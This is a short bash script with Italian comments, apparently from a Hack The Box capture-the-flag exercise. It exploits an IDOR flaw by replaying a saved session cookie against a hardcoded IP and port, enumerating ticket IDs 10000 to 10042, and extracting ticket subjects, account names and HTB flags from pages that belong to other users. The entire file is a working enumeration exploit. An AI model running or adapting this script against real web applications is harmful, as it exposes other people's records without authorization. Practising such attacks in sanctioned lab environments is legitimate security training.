#!/bin/bash
# IDOR: enumera ticket mostrando status reale. Richiede cookies.txt fresco.
# Uso: ./23_ticket_enum.sh [start] [end]
B="${B:-http://154.57.164.78:39263}"
C="cookies.txt"
START="${1:-10000}"
END="${2:-10042}"
[[ -f "$C" ]] || { echo "[-] cookies.txt mancante"; exit 1; }

# controllo sessione
probe=$(curl -s -b "$C" "$B/tickets/10042")
if echo "$probe" | grep -q "Redirecting to /login"; then
  echo "[-] Sessione scaduta. Rilancia ./15_auth_recon.sh e riprova."
  exit 1
fi

echo "[*] Enumero /tickets/${START}..${END}  (mostro solo quelli accessibili)"
for ((i=START; i<=END; i++)); do
  body=$(curl -s -b "$C" "$B/tickets/$i")
  echo "$body" | grep -q "Ticket not found" && continue
  echo "$body" | grep -q "Redirecting to /login" && { echo "/tickets/$i -> 403/redirect (non tuo?)"; continue; }
  subj=$(echo "$body" | grep -oE '<h2>#[0-9]+ - [^<]*' | head -1 | sed 's/<h2>//')
  acct=$(echo "$body" | grep -oE 'Account</span>[[:space:]]*[^<]+' | sed 's/.*Account<\/span>//' | xargs)
  flag=$(echo "$body" | grep -oE 'HTB\{[^}]*\}')
  echo "--- /tickets/$i | subj: ${subj} | account: ${acct}"
  [[ -n "$flag" ]] && echo "    >>> FLAG: ${flag}"
done
